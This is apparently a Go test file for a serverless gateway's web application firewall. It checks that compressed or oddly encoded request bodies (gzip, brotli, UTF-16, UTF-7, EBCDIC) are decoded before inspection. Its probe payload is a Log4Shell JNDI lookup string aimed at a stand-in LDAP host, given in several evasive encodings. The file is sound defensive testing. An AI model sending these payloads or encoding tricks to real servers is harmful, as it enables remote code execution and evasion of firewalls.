package gateway

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"compress/zlib"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/andybalholm/brotli"
	"golang.org/x/text/encoding/charmap"
	"golang.org/x/text/encoding/unicode"
	"golang.org/x/text/encoding/unicode/utf32"

	"github.com/onebox-faas/faas/pkg/api"
)

const wafDecodeJSON = `{"q":"${jndi:ldap://e2e.invalid/a}"}`

// decodeWAFBodyParts is decodeWAFBody on the in-path slots, as values.
func decodeWAFBodyParts(raw []byte, truncated bool, encoding, ctype string, limit int) ([]byte, bool, bool) {
	v := decodeWAFBody(wafBrotliDecodes, raw, truncated, encoding, ctype, limit)
	return v.Body, v.Truncated, v.Sent != nil
}

func gzipBytes(t *testing.T, s string) []byte {
	t.Helper()
	var b bytes.Buffer
	w := gzip.NewWriter(&b)
	_, _ = w.Write([]byte(s))
	_ = w.Close()
	return b.Bytes()
}

func zlibBytes(s string) []byte {
	var b bytes.Buffer
	w := zlib.NewWriter(&b)
	_, _ = w.Write([]byte(s))
	_ = w.Close()
	return b.Bytes()
}

func flateBytes(s string) []byte {
	var b bytes.Buffer
	w, _ := flate.NewWriter(&b, flate.DefaultCompression)
	_, _ = w.Write([]byte(s))
	_ = w.Close()
	return b.Bytes()
}

func brotliBytes(s string) []byte {
	var b bytes.Buffer
	w := brotli.NewWriter(&b)
	_, _ = w.Write([]byte(s))
	_ = w.Close()
	return b.Bytes()
}

// adr: 20261202210153 amendment 9 — the WAF scores the body an app's
// framework parses: inflated (gzip, deflate, br, as Express does), in UTF-8
// whatever charset was declared, and without a byte order mark, each of
// which a client could otherwise use to hide an exploit from every rule.
func TestDecodeWAFBody(t *testing.T) {
	utf16LE, _ := unicode.UTF16(unicode.LittleEndian, unicode.IgnoreBOM).NewEncoder().Bytes([]byte(wafDecodeJSON))
	utf16BE, _ := unicode.UTF16(unicode.BigEndian, unicode.IgnoreBOM).NewEncoder().Bytes([]byte(wafDecodeJSON))
	utf16BOM, _ := unicode.UTF16(unicode.BigEndian, unicode.UseBOM).NewEncoder().Bytes([]byte(wafDecodeJSON))
	utf32LE, _ := utf32.UTF32(utf32.LittleEndian, utf32.IgnoreBOM).NewEncoder().Bytes([]byte(wafDecodeJSON))
	ebcdic, _ := charmap.CodePage037.NewEncoder().Bytes([]byte(wafDecodeJSON))
	bomJSON := append([]byte{0xEF, 0xBB, 0xBF}, wafDecodeJSON...)
	const limit = 1024
	for _, tc := range []struct {
		name, encoding, ctype string
		raw                   []byte
		rawTruncated          bool
		want                  string
		wantTruncated         bool
	}{
		{name: "plain", ctype: "application/json", raw: []byte(wafDecodeJSON), want: wafDecodeJSON},
		{name: "gzip", encoding: "gzip", ctype: "application/json", raw: gzipBytes(t, wafDecodeJSON), want: wafDecodeJSON},
		{name: "GZIP upper case", encoding: " GZIP ", ctype: "application/json", raw: gzipBytes(t, wafDecodeJSON), want: wafDecodeJSON},
		{name: "x-gzip", encoding: "x-gzip", raw: gzipBytes(t, wafDecodeJSON), want: wafDecodeJSON},
		{name: "deflate (zlib)", encoding: "deflate", raw: zlibBytes(wafDecodeJSON), want: wafDecodeJSON},
		{name: "deflate (raw)", encoding: "deflate", raw: flateBytes(wafDecodeJSON), want: wafDecodeJSON},
		{name: "br", encoding: "br", raw: brotliBytes(wafDecodeJSON), want: wafDecodeJSON},
		{name: "gzip then br", encoding: "gzip, br", raw: brotliBytes(string(gzipBytes(t, wafDecodeJSON))), want: wafDecodeJSON},
		{name: "identity", encoding: "identity", raw: []byte(wafDecodeJSON), want: wafDecodeJSON},
		{name: "gzip bomb is cut at the limit", encoding: "gzip", raw: gzipBytes(t, strings.Repeat("a", 1<<20)),
			want: strings.Repeat("a", limit), wantTruncated: true},
		{name: "gzip prefix decodes what it can", encoding: "gzip", raw: gzipBytes(t, wafDecodeJSON+strings.Repeat("b", 4000))[:40],
			rawTruncated: true, want: "", wantTruncated: true},
		{name: "corrupt gzip is scored as sent", encoding: "gzip", raw: []byte("not gzip"), want: "not gzip"},
		// Raw deflate reads most text as a fixed-Huffman block that ends
		// early: a complete body that does not inflate is scored as sent.
		{name: "plain json declared deflate", encoding: "deflate", raw: []byte(wafDecodeJSON), want: wafDecodeJSON},
		{name: "utf-8 BOM dropped", ctype: "application/json", raw: bomJSON, want: wafDecodeJSON},
		{name: "utf-16 little-endian, no BOM", ctype: "application/json; charset=utf-16", raw: utf16LE, want: wafDecodeJSON},
		{name: "utf-16 big-endian, no BOM", ctype: "application/json; charset=utf-16", raw: utf16BE, want: wafDecodeJSON},
		{name: "utf-16 with BOM", ctype: "application/json; charset=UTF-16", raw: utf16BOM, want: wafDecodeJSON},
		{name: "utf-16le", ctype: "text/plain; charset=utf-16le", raw: utf16LE, want: wafDecodeJSON},
		{name: "utf-32", ctype: "application/json; charset=utf-32", raw: utf32LE, want: wafDecodeJSON},
		{name: "utf-7", ctype: "application/json; charset=utf-7", raw: []byte(`{"q":"+ACQAew-jndi:ldap://e2e.invalid/a+AH0-"}`), want: wafDecodeJSON},
		{name: "utf-7 literal plus", ctype: "text/plain; charset=utf-7", raw: []byte("a+-b"), want: "a+b"},
		// iconv-lite drops punctuation from charset names and knows IMAP's
		// UTF-7 (code review of amendment 9).
		{name: "utf-7-imap", ctype: "application/json; charset=utf-7-imap", raw: []byte(`{"q":"&ACQAew-jndi:ldap://e2e.invalid/a&AH0-"}`), want: wafDecodeJSON},
		{name: "utf-7-imap literal ampersand", ctype: "text/plain; charset=UTF-7-IMAP", raw: []byte("a&-b"), want: "a&b"},
		{name: "utf_16le spelling", ctype: "application/json; charset=UTF_16LE", raw: utf16LE, want: wafDecodeJSON},
		{name: "utf 16 spelling", ctype: `application/json; charset="utf 16"`, raw: utf16LE, want: wafDecodeJSON},
		{name: "ucs2 is little-endian", ctype: "application/json; charset=ucs2", raw: utf16LE, want: wafDecodeJSON},
		// Node guesses from the first 100 units: a body that opens in
		// little-endian and pads in big-endian reads as little-endian.
		{name: "utf-16 byte order from the opening", ctype: "application/json; charset=utf-16",
			raw:  append(mustUTF16LEEncode(wafDecodeJSON+strings.Repeat(" ", 40)), bytes.Repeat([]byte{0, 'x'}, 100)...),
			want: wafDecodeJSON + strings.Repeat(" ", 40) + strings.Repeat("\u7800", 100)},
		{name: "ebcdic", ctype: "application/json; charset=ibm037", raw: ebcdic, want: wafDecodeJSON},
		{name: "latin-1 untouched", ctype: "application/x-www-form-urlencoded; charset=iso-8859-1", raw: []byte("q=caf\xe9"), want: "q=caf\xe9"},
		{name: "unknown charset untouched", ctype: "application/json; charset=x-nope", raw: []byte(wafDecodeJSON), want: wafDecodeJSON},
		{name: "gzip and utf-16", encoding: "gzip", ctype: "application/json; charset=utf-16", raw: gzipBytes(t, string(utf16LE)), want: wafDecodeJSON},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got, truncated, _ := decodeWAFBodyParts(tc.raw, tc.rawTruncated, tc.encoding, tc.ctype, limit)
			if tc.name == "gzip prefix decodes what it can" {
				if !strings.HasPrefix(wafDecodeJSON+strings.Repeat("b", 4000), string(got)) || !truncated {
					t.Fatalf("got %q truncated=%v, want a prefix of the body, truncated", got, truncated)
				}
				return
			}
			if string(got) != tc.want || truncated != tc.wantTruncated {
				t.Errorf("got %q truncated=%v, want %q truncated=%v", got, truncated, tc.want, tc.wantTruncated)
			}
		})
	}
}

// adr: 20261202210153 amendment 9 — only codings the WAF can undo are
// inspected, at most EdgeWAFInlineBodyMaxCodings of them.
func TestEdgeWAFInlineBodyCodings(t *testing.T) {
	for _, tc := range []struct {
		enc  string
		want []string
		ok   bool
	}{
		{"", nil, true},
		{"identity", nil, true},
		{"gzip", []string{"gzip"}, true},
		{"Deflate", []string{"deflate"}, true},
		{"gzip, br", []string{"gzip", "br"}, true},
		{"gzip, gzip, gzip", nil, false},
		{"zstd", nil, false},
		{"x-foo", nil, false},
		{"compress", nil, false},
	} {
		got, ok := api.EdgeWAFInlineBodyCodings(tc.enc)
		if ok != tc.ok || strings.Join(got, ",") != strings.Join(tc.want, ",") {
			t.Errorf("%q = %v %v, want %v %v", tc.enc, got, ok, tc.want, tc.ok)
		}
	}
}

// adr: 20261202210153 amendment 9 — a gzip-compressed UTF-16 body reaches
// the emergency check decoded, while the app receives the bytes as sent.
func TestApplyWAFEmergencyDecodesBody(t *testing.T) {
	checker := &fakeWAFEmergency{active: true, body: true, result: WAFEmergencyResult{Outcome: WAFInlineClean}}
	h := (&Handler{}).WithWAFEmergencyChecker(checker)
	utf16LE, _ := unicode.UTF16(unicode.LittleEndian, unicode.IgnoreBOM).NewEncoder().Bytes([]byte(wafDecodeJSON))
	sent := gzipBytes(t, string(utf16LE))
	r := httptest.NewRequest(http.MethodPost, "http://app.example.test/api", bytes.NewReader(sent))
	r.Header.Set("Content-Type", "application/json; charset=utf-16")
	r.Header.Set("Content-Encoding", "gzip")
	if h.applyWAFEmergency(newDeadlineRecorder(), r, App{ID: "app-1", AccountID: "acct-1"}, &wafInlineBody{}) {
		t.Fatal("clean check refused the request")
	}
	if string(checker.last.Body) != wafDecodeJSON || !bytes.Equal(checker.last.SentBody, sent) {
		t.Fatalf("checked body %q (as sent %d bytes), want the decoded JSON and the %d bytes sent", checker.last.Body, len(checker.last.SentBody), len(sent))
	}
	if got, err := io.ReadAll(r.Body); err != nil || !bytes.Equal(got, sent) {
		t.Errorf("app received %d bytes (%v), want the %d bytes sent", len(got), err, len(sent))
	}
}

func mustUTF16LEDecode(s string) []byte {
	out, err := unicode.UTF16(unicode.LittleEndian, unicode.IgnoreBOM).NewDecoder().Bytes([]byte(s))
	if err != nil {
		panic(err)
	}
	return out
}

// Code review of amendment 9: decoding says when it changed the body, so
// the caller scores the bytes as sent too; a BOM alone does not count.
func TestDecodeWAFBodyChanged(t *testing.T) {
	for _, tc := range []struct {
		name, encoding, ctype string
		raw                   []byte
		want                  bool
	}{
		{"plain", "", "application/json", []byte(wafDecodeJSON), false},
		{"bom only", "", "application/json", append([]byte{0xEF, 0xBB, 0xBF}, wafDecodeJSON...), false},
		{"gzip", "gzip", "application/json", gzipBytes(t, wafDecodeJSON), true},
		{"ascii declared utf-16le", "", "application/json; charset=utf-16le", []byte(wafDecodeJSON), true},
		{"corrupt deflate", "deflate", "application/json", []byte(wafDecodeJSON), false},
		{"latin-1", "", "text/plain; charset=iso-8859-1", []byte("caf\xe9"), false},
	} {
		if _, _, got := decodeWAFBodyParts(tc.raw, false, tc.encoding, tc.ctype, 1024); got != tc.want {
			t.Errorf("%s: changed = %v, want %v", tc.name, got, tc.want)
		}
	}
}

// Code review of amendment 9: one request's body is decoded once, at the
// largest limit, and a smaller limit gets a prefix of it.
func TestWAFInlineBodyDecodesOnce(t *testing.T) {
	big := strings.Repeat("a", 3*api.EdgeWAFMaxInlineBodyBytes)
	sent := gzipBytes(t, big)
	r := httptest.NewRequest(http.MethodPost, "http://app.example.test/api", bytes.NewReader(sent))
	r.Header.Set("Content-Encoding", "gzip")
	w := newDeadlineRecorder()
	var b wafInlineBody
	full := b.inspect(w, r, App{ID: "app-1"}, api.EdgeWAFEmergencyMaxBodyBytes, nil)
	decoded := b.decoded
	small := b.inspect(w, r, App{ID: "app-1"}, api.EdgeWAFMaxInlineBodyBytes, nil)
	if string(full.Body) != big || full.Truncated || !bytes.Equal(full.Sent, sent) {
		t.Fatalf("full view = %d bytes (truncated %v, sent %d)", len(full.Body), full.Truncated, len(full.Sent))
	}
	if string(small.Body) != big[:api.EdgeWAFMaxInlineBodyBytes] || !small.Truncated || len(small.Sent) == 0 {
		t.Fatalf("small view = %d bytes (truncated %v, sent %d)", len(small.Body), small.Truncated, len(small.Sent))
	}
	if &b.decoded.Body[0] != &decoded.Body[0] {
		t.Error("the smaller limit decoded the body again")
	}
}

// Code review of amendment 9: brotli readers are pooled, so a reader that
// held a ring buffer decodes the next body correctly.
func TestDecodeWAFBrotliPooled(t *testing.T) {
	for i := range 3 {
		body := fmt.Sprintf(`{"n":%d,"q":"${jndi:ldap://x/a}"}`, i)
		got, err := decodeWAFBrotli(wafBrotliDecodes, brotliBytes(body), 1024)
		if err != nil || string(got) != body {
			t.Fatalf("decode %d = %q, %v", i, got, err)
		}
	}
	// Every slot busy past the wait: the body is scored as sent.
	for range cap(wafBrotliDecodes) {
		wafBrotliDecodes <- struct{}{}
	}
	_, err := decodeWAFBrotli(wafBrotliDecodes, brotliBytes("x"), 1024)
	for range cap(wafBrotliDecodes) {
		<-wafBrotliDecodes
	}
	if !errors.Is(err, errWAFDecodeBusy) {
		t.Fatalf("decode with every slot busy = %v, want errWAFDecodeBusy", err)
	}
	if _, err := decodeWAFBrotli(wafBrotliDecodes, []byte("not brotli at all"), 1024); err == nil {
		t.Error("garbage decoded as brotli")
	}
	if got, err := decodeWAFBrotli(wafBrotliDecodes, brotliBytes("ok"), 1024); err != nil || string(got) != "ok" {
		t.Fatalf("decode after an error = %q, %v", got, err)
	}
}

func mustUTF16LEEncode(s string) []byte {
	out, err := unicode.UTF16(unicode.LittleEndian, unicode.IgnoreBOM).NewEncoder().Bytes([]byte(s))
	if err != nil {
		panic(err)
	}
	return out
}
